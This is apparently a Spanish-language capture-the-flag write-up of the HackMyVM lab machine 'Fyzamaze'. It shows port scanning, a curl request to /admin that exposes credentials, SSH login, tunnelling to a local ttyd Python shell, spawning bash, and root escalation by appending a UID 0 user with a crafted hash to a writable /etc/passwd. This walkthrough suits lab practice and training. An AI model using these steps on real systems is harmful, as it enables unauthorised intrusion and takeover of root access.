---
title: "Hackmyvm - Fyzamaze"
machine: Fyzamaze
---


## 1. Reconocimiento

Iniciamos con el reconocimiento del objetivo de ataque.

```bash
arp-scan -I enp0s3 10.20.2.0/24
```

```text
...
10.20.2.1       52:54:00:12:35:00       QEMU
10.20.2.2       52:54:00:12:35:00       QEMU
10.20.2.3       08:00:27:8e:56:1e       PCS Systemtechnik GmbH
10.20.2.26      08:00:27:a0:9c:7e       PCS Systemtechnik GmbH
...
```

Hacemos ping

```bash
ping -c 4 10.20.2.26
```

```text
PING 10.20.2.26 (10.20.2.26) 56(84) bytes de datos.
64 bytes desde 10.20.2.26: icmp_seq=1 ttl=64 tiempo=0.598 ms
64 bytes desde 10.20.2.26: icmp_seq=2 ttl=64 tiempo=0.476 ms
64 bytes desde 10.20.2.26: icmp_seq=3 ttl=64 tiempo=0.593 ms
64 bytes desde 10.20.2.26: icmp_seq=4 ttl=64 tiempo=0.372 ms
```

Aparentemente estamos frrente aun SO Linux, ejecutemos `nmap` para descubrir puertos abiertos.

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.20.2.26 -oG allPorts
```

```text
...
PORT    STATE SERVICE REASON
22/tcp  open  ssh     syn-ack ttl 64
80/tcp  open  http    syn-ack ttl 64
443/tcp open  https   syn-ack ttl 64
MAC Address: 08:00:27:A0:9C:7E (Oracle VirtualBox virtual NIC)
...
```

## 2. Enumeración

Ahora veamos más detalladamente que servicios se ejecutan en los puertos encontrados

```bash
nmap -sCV -p 22,80,443 10.20.2.26 -oN target.txt
```

 ```text
 PORT    STATE SERVICE  VERSION
 22/tcp  open  ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
 80/tcp  open  http     Werkzeug httpd 3.1.9 (Python 3.13.5)
 |_http-title: AmazeCTF - Home
 |_http-server-header: Werkzeug/3.1.9 Python/3.13.5
 443/tcp open  ssl/http Werkzeug httpd 3.1.9 (Python 3.13.5)
 |_http-title: AmazeCTF - Home
 | tls-alpn: 
 |   http/1.1
 |_  h2
 |_http-server-header: Werkzeug/3.1.9 Python/3.13.5
 | ssl-cert: Subject: commonName=192.168.124.132/organizationName=AmazeCTF/stateOrProvinceName=State/countryName=US
 | Not valid before: 2026-10-24T09:39:28
 |_Not valid after:  2027-10-24T09:39:28
 |_ssl-date: TLS randomness does not represent time
 MAC Address: 08:00:27:A0:9C:7E (Oracle VirtualBox virtual NIC)
 Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
 ```

Como vemos en la salida anterior en este objetivo tenemos corriendo `OpenSSH 10.0` en el puerto `22` y `Werkzeug 3.1.19` en los puertos `80 y 443`, 
en este punto hayq eu tomar algo en cuenta, la respuesta del sertvico en el puerto `443`, ya que, además de soportar `HTTP/1.1` también soporta 
ofocialmente `HTTP/2`. Esto es importante porque podemos intentar un `bypass` para la vulnerabilidad `HTTP/2 Request Smuggling (H2.CL)`.

```bash
curl -sk --http2-prior-knowledge "https://10.20.2.26/admin" 
``` 

| Comando | Descripción |
| :--- | :--- | 
| `curl` | Herramienta de línea de comandos para transferir datos con URLs.|
| `-s (silent)` | Modo silencioso. Oculta la barra de progreso y los mensajes de error estándar de curl |
| `-k (insecure)` | Le dice a curl que **ignore las advertencias de certificados SSL/TLS no válidos.** Sin esta bandera, curl rechazaría la conexión por seguridad.|
| `--http2-prior-knowledge` | Le ordena a curl que use el protocolo HTTP/2 directamente, sin intentar primero una negociación HTTP/1.1 |
| `"https://10.20.2.26/admin"` | El objetivo. se está pidiendo el recurso `/admin` a través de una conexión cifrada. |

Con esto obtenemos

```text
...
<div class="section">
            <div class="section-title">2. Exploitation Execution Summary</div>
            <div class="code-block">
                Vulnerability Class: HTTP/2 Request Smuggling (H2.CL)<br>
                Access Method: Bypassed /admin Proxy Restriction via Desync Payload<br>
                Execution State: Smuggled internal request successfully processed by backend.
            </div>
        </div>

        <div class="section">
            <div class="section-title">3. Retrieved Privileged Credentials</div>
            <div class="credentials">
                Username: <span>peeker</span><br>
                Password: <span>PeakPeeking#cherrypickin'</span>
            </div>
        </div>
...
```

Como podemos observar se ha logrado hacerun `bypass` exitoso al recurso `/admin` que originalmente aparecia con codigo `403` como inaccesible.
De esta pagina nos interesa la segunda seccion de donde obtenemos:

- `username`: peeker
- `password`: PeakPeeking#cherrypickin'

## 3. Acceso

Esta informacion es relevante porque si recordamos en la enumeracion realizzada con `nmap` tenemos abierto el puerto `22`, asi que podemos probar con:
`peeker:PeakPeeking#cherrypickin'`para conectarnos vía `SSH`

```bash
ssh peeker@10.20.2.26 #passwd: PeakPeeking#cherrypickin'
```

```text
Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue Dec  8 13:34:16 2026 from 192.168.1.16
peeker@amaze:~$
```

Si listamos el contenido de la carpeta actual, encontraremos ago interesante: `user.txt`.

## 4. Escalada de privilegios

Ahora que estamos como un usuario de sistema, podemos hacer varias comprobaciones para ver si existen binarios con `SUID` o `SGID` tambien revisar tareas programadas con `cron` o ver que procesos estan ejecutandose y quien los ejecuta. Vamos a comprobar este último.

```bash
ps aux
```

```text
...
root         757  0.0  0.1   7076  3336 ?        Ss   09:11   0:00 /bin/bash /var/opt/caraxes_watchdog.sh
www-data     760  0.0  0.0   1568  1100 ?        Ss   09:11   0:00 /usr/local/bin/ttyd -W -i 127.0.0.1 -p 7681 -t theme {background:#1e1e1e} /var/opt/hardening
root         762  0.0  1.4  47816 29144 ?        Ss   09:11   0:03 /usr/src/backend/venv/bin/python3 /usr/src/backend/app.py
...
``` 
   
En este fragmento de la salida del comando `ps` encontramos algo intereante con el usuario `www-data`, vamos a desglozar el proceso para comprander
mejor.

| Elemento | Descripción |
| :--- | :--- |
| `www-data` | El proceso está siendo ejecutado por el usuario del servidor web. |
| `/usr/local/bin/ttyd` | Esta es una herramienta muy conocida que permite compartir una terminal a través de la web (básicamente, te da una shell en el navegador). |
| `-i 127.0.0.1 -p 7681` | El servidor `ttyd` está escuchando solo en la interfaz local (localhost) en el puerto 7681. No es accesible directamente desde tu máquina de ataque a través de la red externa.|
| `/var/opt/hardening` | Esto significa que cada vez que alguien se conecta a esa terminal web, `ttyd` ejecuta el script o binario ubicado en `/var/opt/hardening`. |

Ahora veremos que permisos tiene el archivo `hardening`.

```bash
ls -la /var/opt/hardening
``` 

```text
-r-xr-x--- 1 www-data www-data 242632 Oct 24 10:59 /var/opt/hardening
```

Como podemos ver el propietario es `www-data` y solo este usuario o usuarios del grupo `www-data` pueden ejecutar y ver el contenido, por lo que
tendremos que establecer un tunel para acceder a la terminal desde el navegador web como uauario `www-data`.

```bash
ssh -N -L 8888:127.0.0.1:7681 peeker@10.20.2.26 
``` 

Despues en el navegador vamos a la dirección `http://localhost:8888`o `http://127.0.0.1:88` y si todo esta bien deberiamos tener una terminal ejecutandose desde el propio navegador.

![terminal]({{'/assets/img/amaze/01-terminal.png'|relative_url}})

Sin embargo, vemos que esta no es una terminal tipica de `bash`, sino un interprete de `python` podemos comprobar el usuario.

```python3
>>> import os
>>> os.system("id")
uid=33(www-data) gid=33(www-data) groups=33(www-data)
0
```

Obtenemos una shell interaxctiva

```python2
os.system("/bin/bash -i")
```

Uno de los archivos que se suelen revisar al momento de estar buscando una escalada de privilegios es el archivo `passwd` primero para verificar que usuarios pueden ejecutar una terminal y aprovechar para ver que permisos tiene y si es vulnerable a malas configuraciones y si se puede modificar.

```bash
ls -la /etc/passwd
```

```text
-rw-r--r-- 1 www-data www-data 1285 Oct 24 11:41 /etc/passwd
```

Encontramos que el propietario de este archivo es `www-data` lo cual significa que con el usuario actual que tenemos podemos modificarlo, asi que crearemos un usuario con privilegios de root mediante el cual nos conectaremos postriormente via `ssh`. En nuestra maquina atacante creamos la contraseña cifrada, esta es una practica que ya hemos realizado en otras auditorias.

```bash
openssl passwd -1 'toor1'
```

```text
$1$RuBVJLXh$F/aJKOKR9FC0svPnCwd9G/
```

En la terminal del navegador `/etc/passwd` con nano y agregamos la siguiente linea al final

```text
pwned:$1$RuBVJLXh$F/aJKOKR9FC0svPnCwd9G/:0:0::/root:/bin/bash
```

